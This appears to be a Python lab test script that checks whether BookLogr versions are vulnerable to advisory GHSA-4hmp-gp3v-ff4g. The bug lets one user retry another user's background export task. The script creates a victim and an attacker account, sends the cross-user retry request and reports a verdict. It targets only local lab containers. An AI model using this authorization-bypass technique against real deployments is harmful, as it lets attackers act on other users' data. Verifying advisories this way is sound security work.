"""BookLogr GHSA-4hmp-gp3v-ff4g: retrying another user's background task.

    python -I -X utf8 test_tasks.py http://127.0.0.1:18203     (1.11.1, expected VULNERABLE)
    python -I -X utf8 test_tasks.py http://127.0.0.1:18204     (1.12.0, expected BLOCKED)

1.11.1 ignores the id in the URL and always retries the first row of the tasks table, so the
victim's task has to be that row. If tasks are left over from an earlier run, this script first
deletes the lab container's database and restarts it, which gives an empty app.

Two things about this app shape the test:
  - A retry that works still answers HTTP 500 on both versions, because the app leaves an extra
    Flask context open. Status codes are printed but never used to decide anything.
  - Nothing retries tasks on a timer. A task runs once in a thread when it is created, so the
    test waits for that to finish and then checks that the row stays still before attacking.

Exit code: 0 when a verdict was reached, 3 when INCONCLUSIVE.
"""

import json
import re
import secrets
import subprocess
import sys
import time
import urllib.error
import urllib.request

BUG = "GHSA-4hmp-gp3v-ff4g"
DB_PATH = "/app/instance/books.db"
DB_READER = """
import json, sqlite3
from datetime import datetime, timezone
con = sqlite3.connect("file:%s?mode=ro", uri=True)
con.row_factory = sqlite3.Row
rows = lambda sql: [dict(r) for r in con.execute(sql)]
print(json.dumps({
    "clock": datetime.now(timezone.utc).strftime("%%Y-%%m-%%d %%H:%%M:%%S.%%f"),
    "first": [r["id"] for r in rows("SELECT id FROM tasks WHERE 1 LIMIT 1")],
    "tasks": {r["id"]: r for r in rows("SELECT * FROM tasks")},
    "files": {r["id"]: r for r in rows("SELECT * FROM files")},
}))
""" % DB_PATH


class Inconclusive(Exception):
    pass


def container_for(base):
    """The lab container behind a base URL. Refuses anything that is not this app's lab container."""
    match = re.fullmatch(r"http://127\.0\.0\.1:(\d+)", base)
    if not match:
        sys.exit("base URL must look like http://127.0.0.1:<port>")
    found = subprocess.run(
        ["docker", "ps", "--filter", f"publish={match[1]}", "--format", "{{.Names}}"],
        capture_output=True, text=True, check=True).stdout.split()
    if len(found) != 1 or not found[0].startswith("idorlab-booklogr-"):
        sys.exit(f"port {match[1]} is not a running idorlab-booklogr container: {found}")
    return found[0]


class Lab:
    def __init__(self, base):
        self.base = base
        self.container = container_for(base)
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))

    def call(self, method, path, token=None, body=None):
        headers = {"Content-Type": "application/json"}
        if token:
            headers["Authorization"] = f"Bearer {token}"
        data = None if body is None else json.dumps(body).encode()
        request = urllib.request.Request(self.base + path, data, headers, method=method)
        try:
            with self.opener.open(request, timeout=20) as response:
                status, raw = response.status, response.read()
        except urllib.error.HTTPError as error:
            status, raw = error.code, error.read()
        try:
            return status, json.loads(raw)
        except ValueError:
            return status, "(HTML error page)" if b"<html" in raw else raw.decode(errors="replace")

    def docker(self, *args):
        result = subprocess.run(["docker", *args], capture_output=True, text=True)
        if result.returncode:
            raise Inconclusive(f"docker {args[0]} failed: {result.stderr.strip()}")
        return result.stdout

    def snapshot(self):
        """Tasks, export files, the row an unfiltered query returns first, and the container clock."""
        data = json.loads(self.docker("exec", self.container, "python", "-c", DB_READER))
        for table in ("tasks", "files"):
            data[table] = {int(k): v for k, v in data[table].items()}
        return data

    def reset(self):
        self.docker("exec", self.container, "rm", "-f", DB_PATH)
        self.docker("restart", self.container)
        deadline = time.monotonic() + 40
        while time.monotonic() < deadline:
            try:
                if self.call("GET", "/")[0] == 200:
                    return
            except OSError:
                pass
            time.sleep(0.5)
        raise Inconclusive("the app did not come back after a reset")

    def new_user(self, role):
        """Register and log in through the app's own API."""
        name = f"{role}-{secrets.token_hex(5)}"
        login = {"email": f"{name}@example.test", "password": secrets.token_urlsafe(18)}
        status, body = self.call("POST", "/v1/register", body={**login, "name": name})
        if status != 201:
            raise Inconclusive(f"could not register {role}: {status} {body}")
        status, body = self.call("POST", "/v1/login", body=login)
        if status != 201:
            raise Inconclusive(f"could not log in {role}: {status} {body}")
        return body["id"], body["access_token"]

    def new_task(self, token, owner_id):
        """Create a CSV export through the API and wait until its one background run is over."""
        status, body = self.call("POST", "/v1/tasks", token, {"type": "csv_export", "data": "{}"})
        if status != 202:
            raise Inconclusive(f"could not create a task: {status} {body}")
        task_id = body["task_id"]
        deadline = time.monotonic() + 10
        while time.monotonic() < deadline:
            task = self.snapshot()["tasks"].get(task_id)
            if task and task["status"] == "success":
                if task["created_by"] != owner_id:
                    raise Inconclusive(f"task {task_id} belongs to user {task['created_by']}")
                return task_id
            time.sleep(0.3)
        raise Inconclusive(f"task {task_id} did not finish")

    def task_seen_by(self, token, task_id):
        status, body = self.call("GET", f"/v1/tasks/{task_id}", token)
        if status != 200:
            raise Inconclusive(f"owner cannot read own task {task_id}: {status} {body}")
        return {"status": body["status"], "updated_on": body["updated_on"].replace("T", " ")}

    def retry(self, token, task_id):
        """Send one retry and report which task rows it re-ran and which export files it made."""
        before = self.snapshot()
        status, body = self.call("POST", f"/v1/tasks/{task_id}/retry", token)
        after = self.snapshot()
        changed = [i for i, row in after["tasks"].items() if row != before["tasks"].get(i)]
        return {
            "before": before, "after": after, "http": status, "body": body,
            "changed": changed,
            # Re-run means the app stamped the row during this request, not merely that it differs.
            "reran": [i for i in changed
                      if before["clock"] < after["tasks"][i]["updated_on"] < after["clock"]],
            "new_files": [f"{f['filename']} (user {f['owner_id']})"
                          for i, f in after["files"].items() if i not in before["files"]],
        }


def brief(row):
    return {k: row[k] for k in ("id", "created_by", "status", "updated_on")}


def run(lab):
    version = lab.call("GET", "/")[1]["version"]
    print(f"BookLogr {version} at {lab.base} ({lab.container}), {BUG}")
    if lab.snapshot()["tasks"]:
        print("  setup: tasks left from an earlier run, resetting to an empty database")
        lab.reset()

    victim_id, victim = lab.new_user("victim")
    attacker_id, attacker = lab.new_user("attacker")
    if victim_id == attacker_id:
        raise Inconclusive("both logins returned the same user")
    victim_task = lab.new_task(victim, victim_id)
    attacker_task = lab.new_task(attacker, attacker_id)
    first = lab.snapshot()["first"]
    if first != [victim_task]:
        raise Inconclusive(f"the first task row is {first}, not the victim's task {victim_task}")
    print(f"  setup: victim is user {victim_id} with task {victim_task} (first row); "
          f"attacker is user {attacker_id} with task {attacker_task}")

    # 1. Owner control. The victim's task is the first row, so this works with or without the bug.
    owner = lab.retry(victim, victim_task)
    if owner["reran"] != [victim_task] or owner["changed"] != [victim_task]:
        raise Inconclusive(f"owner control failed: HTTP {owner['http']} {owner['body']}, "
                           f"rows changed: {owner['changed']}")
    print(f"[1/3] OWNER CONTROL  WORKED      victim POST /v1/tasks/{victim_task}/retry "
          f"-> HTTP {owner['http']} {owner['body']}")
    print(f"        before: {brief(owner['before']['tasks'][victim_task])}")
    print(f"        after:  {brief(owner['after']['tasks'][victim_task])}")
    print(f"        new export file: {owner['new_files']}")

    # Leave the app alone for a moment: the row must not change unless somebody retries it.
    time.sleep(3)
    seen_before = lab.task_seen_by(victim, victim_task)
    if lab.snapshot()["tasks"] != owner["after"]["tasks"]:
        raise Inconclusive("task rows changed on their own while nothing was sent")
    print("        3 s with no retries sent: no task row changed")

    # 2. Attack.
    attack = lab.retry(attacker, victim_task)
    reran = attack["reran"] == [victim_task]
    print(f"[2/3] ATTACK         {'VULNERABLE' if reran else 'BLOCKED':<11} "
          f"attacker POST /v1/tasks/{victim_task}/retry -> HTTP {attack['http']} {attack['body']}")
    print(f"        database before: {brief(attack['before']['tasks'][victim_task])}")
    print(f"        database after:  {brief(attack['after']['tasks'][victim_task])}")
    print(f"        new export file: {attack['new_files'] or 'none'}")

    # 3. State check, through the victim's own session.
    seen_after = lab.task_seen_by(victim, victim_task)
    seen = seen_after != seen_before
    print(f"[3/3] STATE CHECK    {'VULNERABLE' if seen else 'BLOCKED':<11} "
          f"victim's own view of task {victim_task}")
    print(f"        before: {seen_before}")
    print(f"        after:  {seen_after}")
    if reran != seen:
        raise Inconclusive("the database and the victim's view disagree")
    if not reran and (attack["changed"] or attack["new_files"]):
        raise Inconclusive(f"unexpected change: rows {attack['changed']}, "
                           f"files {attack['new_files']}")

    # Extra observations. They do not affect the verdict.
    second_task = lab.new_task(victim, victim_id)
    print("  extra, which task row each request really re-ran:")
    for who, token, target, note in (
            ("victim", victim, second_task, "own task, not the first row"),
            ("attacker", attacker, attacker_task, "own task, not the first row"),
            ("attacker", attacker, 999999, "no such task")):
        result = lab.retry(token, target)
        print(f"        {who} retries task {target} ({note}): HTTP {result['http']}, "
              f"re-ran {result['reran'] or 'nothing'}, "
              f"other rows changed {[i for i in result['changed'] if i not in result['reran']]}, "
              f"new file {result['new_files'] or 'none'}")
    return version, "VULNERABLE" if reran else "BLOCKED"


def main():
    if len(sys.argv) != 2:
        sys.exit(__doc__)
    try:
        version, verdict = run(Lab(sys.argv[1].rstrip("/")))
    except (Inconclusive, OSError) as error:
        print(f"VERDICT INCONCLUSIVE {BUG}: {error}")
        sys.exit(3)
    print(f"VERDICT {verdict} {BUG} on BookLogr {version}")


if __name__ == "__main__":
    main()
